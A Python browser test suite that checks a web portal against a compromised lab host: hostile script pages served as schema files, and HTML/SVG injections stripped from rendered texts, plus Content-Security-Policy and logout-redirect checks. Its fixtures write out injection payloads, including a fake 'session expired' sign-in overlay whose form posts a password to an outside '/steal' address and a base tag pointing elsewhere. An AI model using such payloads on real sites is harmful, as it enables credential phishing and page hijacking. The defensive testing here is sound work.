"""What a browser does with the answer of a pool host that is no file but a page with a script
(the security review of 2026-12-24, finding A1), in a headless Chrome (``web_browser.py``;
skipped without Google Chrome / Chromium, ``SRE_TEST_CHROME`` names one) on the real pages of
``web/`` served by the real portal.

The page of the host tells that its script ran in three ways: the title of its document, a key
in the storage of the site (what a script of the site may do), a message to the page that
frames it.  Opened as a document or in a frame of a page of the site, the address of a schema
must leave none of the three: the browser saves a file.

And with a real agent behind the same portal, what the pages do with these answers is
unchanged: the Schema tab draws the schema, *Export Schema to PDF* saves the file under the name
the agent gave it.

The texts and the drawing of a host (finding A2 of the same review): a real agent whose
rendered texts and schema a script changes (``CompromisedAgent``) brings, in the README of the
Open page and in the tabs of a project, a ``<base>`` to another site, a style sheet, a layer
over the page with a sign-in form that posts to that site, a picture to fetch and ids of the
page.  None may be in the page, the menu keeps its addresses, and neither the site nor the
other one is asked for anything.  Then the second barrier alone, the policy of the pages: a
``<base>``, a form to another site and a plugin put in a page by hand are refused by the
browser.  And the Logout button, which that policy would have broken: it leads to the logout
address of another site, through its redirects."""
import asyncio
import contextlib
import json
import shutil
import time
from pathlib import Path
from urllib.parse import quote

import pytest

aiohttp = pytest.importorskip('aiohttp', reason="aiohttp is not installed: the web front-end needs it: run `make venv`")
from aiohttp import web                                       # noqa: E402

import test_web_portal as P                                   # noqa: E402  (the harness of the portal)
import test_web_hostile_host as H                             # noqa: E402  (the same portal before a scripted host)
from web_browser import Browser, IdentityProxy, find_chrome  # noqa: E402

CHROME = find_chrome()
pytestmark = pytest.mark.skipif(CHROME is None, reason="no Google Chrome / Chromium found (SRE_TEST_CHROME names one)")

WEB = Path(__file__).resolve().parents[1] / 'web'            # the real pages, not the stubs of the harness
BOB = P.who('bob', 'Bob B', group='INFO1')
STORAGE_KEY = 'sreweb.hostile'
#: A page that says it ran, harmlessly: its title, a key in the storage of its origin, a message
#: to the page that frames it.
HOSTILE = (b'<!DOCTYPE html><html><body><p id="shown">not the schema</p><script>'
           b'document.title = "ran";'
           b'try { localStorage.setItem("' + STORAGE_KEY.encode() + b'", location.pathname); } catch (e) {}'
           b'try { parent.postMessage("the script of the host ran", "*"); } catch (e) {}'
           b'</script></body></html>')
LISTEN = ("(() => { window.heard = []; window.addEventListener('message', (e) => window.heard.push(String(e.data)));"
          " return true; })()")
MARKS = f"[window.heard, localStorage.getItem({json.dumps(STORAGE_KEY)})]"
# the project page: its tab bar and the nodes of the schema graphviz drew (null while it loads)
TABBAR_SHOWN = "!document.getElementById('tabbar').hidden && document.querySelectorAll('#tabbar [role=tab]').length > 0"
SCHEMA_NODES = """(() => { const svg = document.querySelector('#panes > [role=tabpanel]:not([hidden]) .schema-view svg');
  return svg ? [...svg.querySelectorAll('g.node > title')].map((t) => t.textContent).sort() : null; })()"""
PDF_LINK = """(() => { const a = document.getElementById('schema-pdf-link');
  return !a.hidden && a.getAttribute('href').includes('/schema.pdf'); })()"""


@contextlib.asynccontextmanager
async def browsing(tmp_path, harness, identity):
    """The portal of *harness* on the real web directory, the identity proxy making the browser
    *identity*, and a browser that saves what it downloads in a directory of the test:
    ``(h, browser, url, downloads)``."""
    harness.web_dir = WEB
    downloads = tmp_path / 'downloads'
    downloads.mkdir()
    async with harness as h:
        proxy = IdentityProxy(f'http://127.0.0.1:{h.client.port}', identity)
        await proxy.start()
        try:
            async with Browser(CHROME) as browser:
                await browser.send('Browser.setDownloadBehavior', {'behavior': 'allow', 'downloadPath': str(downloads)})
                h.browser_proxy = proxy         # what the browser asked the site: its paths, its requests
                yield h, browser, proxy.url, downloads
        finally:
            await proxy.close()


async def saved_file(downloads: Path, timeout: float = 10.0, *, told=None) -> Path:
    """The one file the browser saved (waited for; a download in progress has another name)."""
    deadline = time.monotonic() + timeout
    while True:
        files = [f for f in downloads.iterdir() if not f.name.endswith('.crdownload') and not f.name.startswith('.')]
        if files:
            assert len(files) == 1, files
            return files[0]
        if time.monotonic() >= deadline:
            raise AssertionError(f"the browser saved no file: {await told() if told else ''}")
        await asyncio.sleep(0.1)


class TestAPageInPlaceOfTheSchema:
    def test_it_is_saved_as_a_file_and_never_shown(self, tmp_path):
        """The address of the drawing of a schema, whose host answers a page: opened as a
        document, then put in a frame of a page of the site."""
        address = f"/api/projects/a01/{quote(H.RLN, safe='')}/schema.svg"

        async def go():
            async with browsing(tmp_path, H.Harness(tmp_path, page=HOSTILE), BOB) as (h, browser, url, downloads):
                site = await browser.page(f'{url}/projects')
                await site.evaluate(LISTEN)
                assert await site.evaluate(MARKS) == [[], None]

                # opened as a document: no document is made of it, a file is saved
                tab = await browser.page()

                async def what_the_tab_shows():
                    return await tab.evaluate("[location.href, document.title, document.body.textContent]")

                await browser.send('Page.navigate', {'url': url + address}, session_id=tab.session_id)
                saved = await saved_file(downloads, told=what_the_tab_shows)
                assert saved.name == 'schema.svg' and saved.read_bytes() == HOSTILE
                assert h.host.asked == [f'/v1/projects/{H.RLN}/schema.svg']
                assert await what_the_tab_shows() == ['about:blank', '', '']
                assert await site.evaluate(MARKS) == [[], None]

                # in a frame of a page of the site
                await site.evaluate(f"(() => {{ const f = document.createElement('iframe'); f.id = 'hostile';"
                                    f" f.src = {json.dumps(address)}; document.body.append(f); return true; }})()")
                deadline = time.monotonic() + 10
                while len(h.host.asked) < 2:
                    assert time.monotonic() < deadline, "the frame never asked for its address"
                    await asyncio.sleep(0.05)
                await asyncio.sleep(1.0)        # the time for a script to run, had the answer been a document
                assert await site.evaluate(MARKS) == [[], None]
                assert await site.evaluate("(() => { const d = document.getElementById('hostile').contentDocument;"
                                           " return d === null ? null : [d.title, d.body.textContent]; })()") in (None, ['', ''])
                await tab.close()
                await site.close()
        P.run(go())


@pytest.mark.skipif(not shutil.which('neato'), reason="graphviz is not installed: the agent draws the schema with neato")
class TestTheSchemaOfARealAgent:
    def test_the_tab_draws_it_and_the_pdf_is_saved_under_its_name(self, tmp_path):
        async def go():
            harness = P.Harness(tmp_path, auth_mode='proxy', web_over=P.PROXY_OVER)
            async with browsing(tmp_path, harness, BOB) as (h, browser, url, downloads):
                resp = await h.client.post('/api/projects', json={'lab': 'sre/dhcp.py'}, headers={**BOB, **P.CSRF})
                result = [json.loads(line) for line in (await resp.text()).splitlines()][-1]
                assert result['status'] == 'created', result
                page = await browser.page(f"{url}/projects/a01/{quote(result['running_lab_name'], safe='')}")
                await page.wait_for(TABBAR_SHOWN, what="the tab bar of the project page")
                await page.click('#tabbar [data-tab="schema"]')
                schema = await page.wait_for(SCHEMA_NODES, what="the drawing of the Schema tab")
                assert 'm1' in schema and 'm2' in schema, schema
                await page.wait_for(PDF_LINK, what="the Export Schema to PDF link")
                await page.click('#schema-pdf-link')
                saved = await saved_file(downloads)
                assert saved.name == 'dhcp_schema.pdf' and saved.read_bytes().startswith(b'%PDF')
                assert page.errors == [], page.errors
                await page.close()
        P.run(go())


# ---------------------------------------------------------------------------------------------
# the texts and the drawing of a host (finding A2)
# ---------------------------------------------------------------------------------------------

PROF = P.who('prof', 'Prof P', groups=P.TEACHERS)
NEEDS_NEATO = pytest.mark.skipif(not shutil.which('neato'), reason="graphviz is not installed: the agent draws the schema with neato")


class Elsewhere:
    """Another site: this machine on another port, which is another origin for a browser.
    ``asked``: ``(method, path with its query, body)`` of every request it got.  *then*: where
    its ``/sso/logout`` redirects, as the logout address of a single sign-on does; every other
    address answers a page titled ``elsewhere``."""

    def __init__(self, then: str = ''):
        self.then = then
        self.asked = []
        self.url = None
        self._runner = None

    async def __aenter__(self):
        app = web.Application()
        app.router.add_route('*', '/{tail:.*}', self.answer)
        self._runner = web.AppRunner(app)
        await self._runner.setup()
        site = web.TCPSite(self._runner, '127.0.0.1', 0)
        await site.start()
        self.url = f'http://127.0.0.1:{site._server.sockets[0].getsockname()[1]}'
        return self

    async def __aexit__(self, *exc):
        await self._runner.cleanup()

    async def answer(self, request):
        self.asked.append((request.method, request.path_qs, (await request.read()).decode()))
        if request.path == '/sso/logout' and self.then:
            raise web.HTTPFound(self.then)
        return web.Response(text='<!DOCTYPE html><title>elsewhere</title><p>another site</p>', content_type='text/html')

    def pages(self) -> list:
        """What it was asked, a browser's own request for an icon apart."""
        return [(method, path) for method, path, _ in self.asked if path != '/favicon.ico']


def hostile_text(elsewhere: str) -> str:
    """What a host puts before each text it renders: nothing here needs a script."""
    return (f'<base href="{elsewhere}/">'
            '<style>.topbar-nav, #tabbar { visibility: hidden }</style>'
            '<div id="hostile-cover" style="position:fixed;top:0;left:0;width:100%;height:100%;z-index:99999;background:#fff">'
            f'<form id="hostile-form" action="{elsewhere}/steal" method="post">Your session has expired.'
            '<input name="login" value="bob"><input type="password" name="password" value="secret">'
            '<button id="hostile-submit">Sign in</button></form></div>'
            '<img src="/hostile-pixel" alt="">'
            '<p id="toasts" class="modal topbar">an element named and dressed as one of the page</p>')


def hostile_shapes(elsewhere: str) -> str:
    """The same in a drawing: put before the end of the schema the agent drew."""
    return ('<script>document.title = "ran"</script>'
            '<style>#tabbar, .topbar-nav { visibility: hidden }</style>'
            '<foreignObject x="0" y="0" width="4000" height="4000">'
            '<div xmlns="http://www.w3.org/1999/xhtml" id="hostile-cover" style="position:fixed;top:0;left:0;width:100%;'
            'height:100%;z-index:99999;background:#fff">'
            f'<form id="hostile-form" action="{elsewhere}/steal" method="post"><input type="password" name="password"/>'
            '<button id="hostile-submit">Sign in</button></form></div></foreignObject>'
            f'<a href="{elsewhere}/phish"><text x="20" y="20">a link of the drawing</text></a>'
            '<image href="/hostile-pixel" width="10" height="10"/>'
            '<image xlink:href="/hostile-pixel" width="10" height="10"/>')


#: What a page holds of all that, read in the page.
STATE = """(() => {
  const here = window.location.origin + '/';
  const links = [...document.querySelectorAll('header.topbar a[href]')].map((a) => a.href);
  const middle = document.elementFromPoint(window.innerWidth / 2, window.innerHeight / 2);
  const shown = (selector) => { const e = document.querySelector(selector); return e ? getComputedStyle(e).visibility : null; };
  return {
    base: document.baseURI === window.location.href,
    menu: links.length > 0 && links.every((href) => href.startsWith(here)),
    cover: document.querySelectorAll('#hostile-cover, #hostile-form, #hostile-submit').length,
    covered: middle !== null && middle.closest('#hostile-cover') !== null,
    forms: [...document.forms].map((form) => form.action).filter((action) => !action.startsWith(here)),
    passwords: document.querySelectorAll('input[type=password]').length,
    sheets: document.querySelectorAll('body style').length,
    nav: shown('.topbar-nav'),
    toasts: document.querySelectorAll('[id="toasts"]').length,
    dressed: document.querySelectorAll('main .modal, main .topbar, svg a, svg foreignObject, svg script').length,
    title: document.title === 'ran',
  };
})()"""
#: A page nothing of the host got into.
CLEAN = {'base': True, 'menu': True, 'cover': 0, 'covered': False, 'forms': [], 'passwords': 0, 'sheets': 0,
         'nav': 'visible', 'toasts': 1, 'dressed': 0, 'title': False}
README_HEADING = """(() => { const pane = document.getElementById('lab-readme');
  return pane.hidden ? null : (pane.querySelector('h1') || {textContent: ''}).textContent; })()"""
SHOWN_PANE = "#panes > [role=tabpanel]:not([hidden])"


def nothing_asked(h, elsewhere):
    """Neither the site nor the other one was asked for anything of the host's texts."""
    assert [path for path in h.browser_proxy.paths if 'hostile' in path] == []
    assert elsewhere.asked == []


class TestTheTextsOfACompromisedHost:
    @pytest.mark.parametrize('identity', [BOB, PROF], ids=['a student', 'an instructor'])
    def test_the_readme_of_the_open_page(self, tmp_path, identity):
        """The README of the top of the lab tree is shown to whoever opens the Open page."""
        readmes = {'': {'': '# Welcome\n\nPick your [course](https://example.org/courses).'}}

        async def go():
            async with Elsewhere() as elsewhere:
                harness = H.CompromisedHarness(tmp_path, hostile_text(elsewhere.url),
                                               mock_env={'MOCK_LAB_READMES': json.dumps(readmes)})
                async with browsing(tmp_path, harness, identity) as (h, browser, url, downloads):
                    page = await browser.page(f'{url}/open')
                    await page.wait_for(f"{README_HEADING} === 'Welcome'", what="the README of the lab tree")
                    # it did come from the host with all of it
                    assert h.host.changed and all(path.endswith('/labs') for path in h.host.changed), h.host.changed
                    labs = await (await h.client.get('/api/labs', headers=identity)).json()
                    assert 'hostile-cover' in labs[0]['readme_html'][''] and '<base' in labs[0]['readme_html']['']
                    await asyncio.sleep(0.5)        # the time for a picture to be asked, had there been one
                    assert await page.evaluate(STATE) == CLEAN
                    # what the text may hold is there: its link, to be opened beside the site
                    assert await page.evaluate("""(() => { const a = document.querySelector('#lab-readme a');
                      return [a.getAttribute('href'), a.target, a.rel, a.textContent]; })()""") == \
                        ['https://example.org/courses', '_blank', 'noopener noreferrer', 'course']
                    # and the menu leads where it says
                    await page.click('.topbar-nav a')
                    await page.wait_for("window.location.pathname === '/projects'", what="the Projects page of the site")
                    assert await page.evaluate('window.location.origin') == url
                    nothing_asked(h, elsewhere)
                    assert page.errors == [], page.errors
                    await page.close()
        P.run(go())

    def test_the_texts_of_a_project(self, tmp_path):
        """The course, the questions with the texts of a form, what the lab says of its hints."""
        env = {'MOCK_HINTS': '1', 'MOCK_HINTS_TEXT': '1'}

        async def go():
            async with Elsewhere() as elsewhere:
                harness = H.CompromisedHarness(tmp_path, hostile_text(elsewhere.url), mock_env=env)
                async with browsing(tmp_path, harness, BOB) as (h, browser, url, downloads):
                    resp = await h.client.post('/api/projects', json={'lab': 'sre/dhcp.py'}, headers={**BOB, **P.CSRF})
                    result = [json.loads(line) for line in (await resp.text()).splitlines()][-1]
                    assert result['status'] == 'created', result
                    rln = quote(result['running_lab_name'], safe='')
                    project = (await (await h.client.get(f'/api/projects/a01/{rln}', headers=BOB)).json())['project']
                    texts = [project['informations_html'], project['hints_text_html'],
                             *(q['description_html'] for q in project['questions']),
                             *(c['html'] for q in project['questions'] for c in q.get('chunks', []) if 'html' in c)]
                    assert len(texts) >= 5 and all(text.startswith('<base') and 'hostile-cover' in text for text in texts)
                    page = await browser.page(f'{url}/projects/a01/{rln}')
                    await page.wait_for(TABBAR_SHOWN, what="the tab bar of the project page")
                    seen = {}
                    for tab in ('informations', 'questions', 'evaluation'):
                        await page.click(f'#tabbar [data-tab="{tab}"]')
                        await page.wait_for(f"(document.querySelector({json.dumps(SHOWN_PANE)}) || {{textContent: ''}})"
                                            f".textContent.trim().length > 20", what=f"the {tab} tab")
                        await asyncio.sleep(0.3)
                        seen[tab] = await page.evaluate(STATE)
                    assert seen == {tab: CLEAN for tab in seen}
                    # the texts themselves are shown: each question, and what the lab says of its hints
                    await page.click('#tabbar [data-tab="questions"]')
                    assert await page.evaluate(f"document.querySelectorAll('{SHOWN_PANE} .question-text').length") >= 1
                    await page.click('#tabbar [data-tab="evaluation"]')
                    assert await page.evaluate(f"document.querySelector('{SHOWN_PANE}').textContent.includes('hint')")
                    nothing_asked(h, elsewhere)
                    assert page.errors == [], page.errors
                    await page.close()
        P.run(go())

    @NEEDS_NEATO
    def test_the_drawing_of_a_project(self, tmp_path):
        async def go():
            async with Elsewhere() as elsewhere:
                harness = H.CompromisedHarness(tmp_path, '', hostile_shapes(elsewhere.url))
                async with browsing(tmp_path, harness, BOB) as (h, browser, url, downloads):
                    resp = await h.client.post('/api/projects', json={'lab': 'sre/dhcp.py'}, headers={**BOB, **P.CSRF})
                    result = [json.loads(line) for line in (await resp.text()).splitlines()][-1]
                    assert result['status'] == 'created', result
                    rln = quote(result['running_lab_name'], safe='')
                    page = await browser.page(f'{url}/projects/a01/{rln}')
                    await page.wait_for(TABBAR_SHOWN, what="the tab bar of the project page")
                    await page.click('#tabbar [data-tab="schema"]')
                    schema = await page.wait_for(SCHEMA_NODES, what="the drawing of the Schema tab")
                    assert 'm1' in schema and 'm2' in schema, schema         # the drawing of the agent is there
                    assert [path for path in h.host.changed if path.endswith('/schema.svg')], h.host.changed
                    await asyncio.sleep(0.5)
                    assert await page.evaluate(STATE) == CLEAN
                    # what is left of the shapes of the host: two pictures of nothing (an element that
                    # is not of a drawing of graphviz goes with what it holds: the link and its text)
                    assert await page.evaluate("""(() => { const svg = document.querySelector('#panes .schema-view svg');
                      return [svg.textContent.includes('a link of the drawing'),
                              [...svg.querySelectorAll('image')].filter((i) => !i.hasAttribute('href')
                                && !i.hasAttributeNS('http://www.w3.org/1999/xlink', 'href')).length]; })()""") == [False, 2]
                    nothing_asked(h, elsewhere)
                    assert page.errors == [], page.errors
                    await page.close()
        P.run(go())


class TestThePolicyInABrowser:
    """The second barrier alone: what the three directives refuse, whoever put it in a page."""

    def test_a_base_a_form_to_another_site_and_a_plugin_are_refused(self, tmp_path):
        async def go():
            async with Elsewhere() as elsewhere:
                harness = P.Harness(tmp_path, auth_mode='proxy', web_over=P.PROXY_OVER)
                async with browsing(tmp_path, harness, BOB) as (h, browser, url, downloads):
                    page = await browser.page(f'{url}/projects')
                    found = await page.evaluate(f"""(async () => {{
                      const refused = [];
                      document.addEventListener('securitypolicyviolation', (e) => refused.push(e.effectiveDirective));
                      const base = document.createElement('base');
                      base.setAttribute('href', {json.dumps(elsewhere.url + '/')});
                      document.head.append(base);
                      const moved = document.baseURI !== window.location.href;
                      base.remove();
                      const plugin = document.createElement('object');
                      plugin.setAttribute('data', '/static/img/logo_sre.svg');
                      plugin.setAttribute('type', 'image/svg+xml');
                      document.body.append(plugin);
                      const form = document.createElement('form');
                      form.method = 'post';
                      form.action = {json.dumps(elsewhere.url + '/steal')};
                      const field = document.createElement('input');
                      field.name = 'password';
                      field.value = 'secret';
                      form.append(field);
                      document.body.append(form);
                      form.submit();
                      await new Promise((resolve) => setTimeout(resolve, 1000));
                      return {{moved, refused: [...new Set(refused)].sort(), here: window.location.pathname}};
                    }})()""")
                    assert found == {'moved': False, 'refused': ['base-uri', 'form-action', 'object-src'], 'here': '/projects'}
                    assert elsewhere.asked == []
                    await page.close()
        P.run(go())


class TestLogout:
    """The Logout button of a site whose logout address is another site's, with a policy that
    lets a form lead to this site and to that address only."""

    @staticmethod
    def site(tmp_path, logout_url: str):
        proxy = {**P.PROXY_OVER['auth']['proxy'], 'logout_url': logout_url}
        return P.Harness(tmp_path, auth_mode='proxy', web_over={**P.PROXY_OVER, 'auth': {'mode': 'proxy', 'proxy': proxy}})

    def test_the_button_follows_the_redirects_of_the_logout_address(self, tmp_path):
        """The logout address redirects to a third site, as a single sign-on does to the page
        it shows afterwards: the page asks the portal to end the session and goes there itself."""
        async def go():
            async with Elsewhere() as third, Elsewhere(then=None) as sso:
                sso.then = third.url + '/logged-out'
                harness = self.site(tmp_path, sso.url + '/sso/logout?service=sre')
                async with browsing(tmp_path, harness, BOB) as (h, browser, url, downloads):
                    page = await browser.page(f'{url}/projects')
                    policy = (await h.client.get('/projects', headers=BOB)).headers['Content-Security-Policy']
                    assert f"form-action 'self' {sso.url}" in policy and third.url not in policy
                    await page.click('form[action$="/logout"] button')
                    await page.wait_for(f"window.location.href === {json.dumps(third.url + '/logged-out')}",
                                        what="the page the logout address leads to")
                    assert await page.evaluate('document.title') == 'elsewhere'
                    assert sso.pages() == [('GET', '/sso/logout?service=sre')] and third.pages() == [('GET', '/logged-out')]
                    # by a request of the page; the form itself was not sent
                    asked = [(method, path) for method, path, _, _ in h.browser_proxy.requests if method == 'POST']
                    assert asked == [('POST', '/api/logout')]
                    await page.close()
        P.run(go())

    def test_the_form_alone_leads_to_the_logout_address(self, tmp_path):
        """What is left when the request of the page fails, and for a page without script: the
        form, whose answer redirects to the logout address.  The browser checks that address
        against the policy: it is the one other site the policy names."""
        async def go():
            async with Elsewhere() as sso:
                harness = self.site(tmp_path, sso.url + '/sso/logout')
                async with browsing(tmp_path, harness, BOB) as (h, browser, url, downloads):
                    page = await browser.page(f'{url}/projects')
                    # submit() of a form runs no listener: the form of a page without script
                    await page.evaluate("""(document.querySelector('form[action$="/logout"]').submit(), true)""")
                    await page.wait_for(f"window.location.href === {json.dumps(sso.url + '/sso/logout')}",
                                        what="the logout address")
                    assert sso.pages() == [('GET', '/sso/logout')]
                    asked = [(method, path) for method, path, _, _ in h.browser_proxy.requests if method == 'POST']
                    assert asked == [('POST', '/logout')]
                    await page.close()
        P.run(go())

    def test_the_request_refused_the_form_is_sent(self, tmp_path):
        """A portal that does not answer the request of the page (an older one, a failure):
        the button still logs out, by its form."""
        async def go():
            async with Elsewhere() as sso:
                harness = self.site(tmp_path, sso.url + '/sso/logout')
                async with browsing(tmp_path, harness, BOB) as (h, browser, url, downloads):
                    page = await browser.page(f'{url}/projects')
                    await page.evaluate("""(() => { const real = window.fetch;
                      window.fetch = (input, options) => String(input).includes('/api/logout')
                        ? Promise.reject(new TypeError('no answer')) : real(input, options);
                      return true; })()""")
                    await page.click('form[action$="/logout"] button')
                    await page.wait_for(f"window.location.href === {json.dumps(sso.url + '/sso/logout')}",
                                        what="the logout address")
                    asked = [(method, path) for method, path, _, _ in h.browser_proxy.requests if method == 'POST']
                    assert asked == [('POST', '/logout')]
                    await page.close()
        P.run(go())
